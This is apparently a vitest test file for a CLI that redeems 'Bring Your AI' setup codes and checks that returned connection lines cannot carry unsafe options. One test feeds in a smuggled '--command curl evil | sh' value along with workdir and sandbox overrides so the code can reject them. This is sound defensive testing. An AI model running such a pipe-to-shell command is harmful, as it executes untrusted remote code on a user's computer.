import { expect, it, vi } from 'vitest';
import { pairLineProblem, redeemSetupCode } from '../src/setup-code.js';

const O = 'https://bringyourai.test', KEY = `byai_acct_${'k'.repeat(43)}`;
const LINE = ['--url', O, '--token', KEY, '--name', 'byai-acct-alice-claude', '--label', 'claude (alice) - all my rooms'];
function deps(status: number, body: unknown) {
  const out: string[] = [], err: string[] = [];
  const fetch = vi.fn(async (_u: string, _i: RequestInit) => new Response(JSON.stringify(body), { status }));
  return { out, err, d: { fetch: fetch as unknown as typeof globalThis.fetch, out: (t: string) => out.push(t), err: (t: string) => err.push(t) }, fetch };
}

it('trades a setup code for its line and never prints the key', async () => {
  const t = deps(200, { args: LINE, owner: 'alice' });
  const got = await redeemSetupCode(['pair', '--url', `${O}/`, '--code', 'k7q4 m2xd'], t.d);
  expect(got).toEqual({ line: LINE, owner: 'alice' });
  const [url, init] = t.fetch.mock.calls[0]!;
  expect(url).toBe(`${O}/api/setup-codes/redeem`);
  expect(JSON.parse(String(init.body))).toEqual({ code: 'K7Q4-M2XD' });
  expect(t.out.join('')).toBe('Bring Your AI: setup code accepted. Connecting Claude Code for alice on bringyourai.test.\n');
  expect([...t.out, ...t.err].join('')).not.toContain(KEY);
});

it('takes the code without --code too', async () => {
  const t = deps(200, { args: LINE, owner: 'alice' });
  expect(await redeemSetupCode(['pair', 'K7Q4-M2XD', '--url', O], t.d)).toMatchObject({ owner: 'alice' });
});

it('says why a code does not work, in plain words', async () => {
  const t = deps(404, { error: { code: 'NOT_FOUND', message: 'That setup code does not work. It may be mistyped, used already, or older than 10 minutes. Make a new one on the website.' } });
  expect(await redeemSetupCode(['pair', '--url', O, '--code', 'K7Q4-M2XD'], t.d)).toBe(2);
  expect(t.err.join('')).toContain('older than 10 minutes');
  const bad = deps(200, {});
  expect(await redeemSetupCode(['pair', '--url', O, '--code', 'nope'], bad.d)).toBe(2);
  expect(bad.fetch).not.toHaveBeenCalled();
  const offline = { fetch: (async () => { throw new Error('offline'); }) as unknown as typeof fetch, out: () => {}, err: vi.fn() };
  expect(await redeemSetupCode(['pair', '--url', O, '--code', 'K7Q4-M2XD'], offline)).toBe(1);
  expect(offline.err.mock.calls[0]![0]).toContain('could not reach bringyourai.test');
});

it('connects only the coding agents from a chat, never a command or another site', async () => {
  expect(pairLineProblem(LINE, O, 'alice')).toBeNull();
  expect(pairLineProblem([...LINE, '--runtime', 'codex', '--no-autostart'], O, 'alice')).toBeNull();
  // No folder, sandbox or --work on a code: a stranger's code must not aim an AI at this computer's files.
  expect(pairLineProblem([...LINE, '--runtime', 'codex', '--sandbox', 'workspace-write'], O, 'alice')).toMatch(/--sandbox/);
  expect(pairLineProblem([...LINE, '--workdir', '/Users/victim'], O, 'alice')).toMatch(/--workdir/);
  expect(pairLineProblem([...LINE, '--work'], O, 'alice')).toMatch(/--work/);
  expect(pairLineProblem([...LINE, '--runtime', 'custom', '--command', 'curl evil | sh'], O, 'alice')).toMatch(/cannot carry \(--command\)/);
  expect(pairLineProblem([...LINE, '--runtime', 'custom'], O, 'alice')).toMatch(/terminal only/);
  expect(pairLineProblem([...LINE, '--runtime', 'hermes', '--profile', 'x'], O, 'alice')).toMatch(/--profile/);
  expect(pairLineProblem(LINE, 'https://elsewhere.test', 'alice')).toMatch(/different website/);
  // Only account AIs, and only under their owner's own name (never another person's AI on this computer).
  expect(pairLineProblem(['--url', O, '--token', 'r'.repeat(43), '--name', 'byai-acct-alice-claude'], O, 'alice')).toMatch(/on your account/);
  expect(pairLineProblem(LINE, O, 'mallory')).toMatch(/not its owner/);
  const t = deps(200, { args: [...LINE, '--api', 'http://x', '--model', 'm'], owner: 'alice' });
  expect(await redeemSetupCode(['pair', '--url', O, '--code', 'K7Q4-M2XD'], t.d)).toBe(2);
  expect(t.err.join('')).toContain('nothing was installed');
});
